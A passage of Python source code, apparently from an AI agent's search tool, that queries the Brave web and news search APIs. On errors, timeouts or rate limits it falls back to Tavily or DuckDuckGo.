            return await self._search_duckduckgo(query, limit, freshness)
        except Exception as e:
            logger.error(f"Tavily search failed: {e}")
            return await self._search_duckduckgo(query, limit, freshness)

    async def _search_brave(
        self, query: str, limit: int, api_key: str, freshness: str = None
    ) -> List[Dict]:
        """Premium web search via Brave Search API."""
        url = "https://api.search.brave.com/res/v1/web/search"
        headers = {
            "Accept": "application/json",
            "Accept-Encoding": "gzip",
            "X-Subscription-Token": api_key,
        }
        params = {
            "q": query,
            "count": _clamp_limit(limit, 10),
            "extra_snippets": True,
            "spellcheck": 1,
        }
        if freshness and freshness in ("pd", "pw", "pm", "py"):
            params["freshness"] = freshness

        try:
            response = await self._get_http_client().get(
                url, headers=headers, params=params
            )

            if response.status_code == 401:
                logger.warning("Brave API key invalid, falling back")
                return (
                    await self._search_tavily(
                        query, limit, tavily_api_key(), freshness
                    )
                    if tavily_api_key()
                    else await self._search_duckduckgo(query, limit, freshness)
                )
            if response.status_code == 429:
                logger.warning("Brave rate limit hit, falling back")
                return (
                    await self._search_tavily(
                        query, limit, tavily_api_key(), freshness
                    )
                    if tavily_api_key()
                    else await self._search_duckduckgo(query, limit, freshness)
                )

            response.raise_for_status()
            data = response.json()

            results = []
            for result in data.get("web", {}).get("results", []):
                snippet = result.get("description", result.get("snippet", ""))
                snippet = re.sub(r"<[^>]+>", "", snippet)
                # Append extra snippets for richer context
                extra = result.get("extra_snippets", [])
                if extra:
                    snippet += " ... " + " ... ".join(
                        re.sub(r"<[^>]+>", "", s) for s in extra[:2]
                    )
                results.append(
                    {
                        "title": result.get("title", "Untitled"),
                        "url": result.get("url", ""),
                        "snippet": snippet,
                        "_source_provider": "brave",
                    }
                )

            if not results:
                return []
            return results
        except httpx.TimeoutException:
            logger.warning("Brave timed out, falling back to DuckDuckGo")
            return await self._search_duckduckgo(query, limit, freshness)
        except Exception as e:
            logger.error(f"Brave search failed: {e}")
            return await self._search_duckduckgo(query, limit, freshness)

    async def _news_brave(
        self, query: str, limit: int, api_key: str, freshness: str = "pw"
    ) -> List[Dict]:
        """News search via Brave News API."""
        url = "https://api.search.brave.com/res/v1/news/search"
        headers = {
            "Accept": "application/json",
            "Accept-Encoding": "gzip",
            "X-Subscription-Token": api_key,
        }
        params = {
            "q": query,
            "count": _clamp_limit(limit, 20),
            "spellcheck": 1,
            "freshness": freshness,
        }

        try:
            response = await self._get_http_client().get(
                url, headers=headers, params=params
            )

            if response.status_code in (401, 429):
                logger.warning(f"Brave news API returned {response.status_code}")
                raise ToolExecutionError(
                    "search_news",
                    "Brave News API rejected the request",
                    retryable=response.status_code == 429,
                )

            response.raise_for_status()
            data = response.json()

            results = []
            for article in data.get("results", []):
                snippet = article.get("description", "")
                snippet = re.sub(r"<[^>]+>", "", snippet)
                results.append(
                    {
                        "title": article.get("title", "Untitled"),
                        "url": article.get("url", ""),
                        "snippet": snippet,
                        "source": article.get("meta_url", {}).get("hostname", ""),
                        "date": article.get("age", ""),
                        "_source_provider": "brave",
                    }
                )

            if not results:
                return []
            return results
        except ToolExecutionError:
            raise
        except httpx.TimeoutException as exc:
            logger.warning("Brave news timed out")
            raise ToolExecutionError(
                "search_news", "News search timed out", retryable=True
            ) from exc
        except Exception as e:
            logger.error(f"Brave news search failed: {e}")
            raise ToolExecutionError(
                "search_news", "News search failed", retryable=True
            ) from e
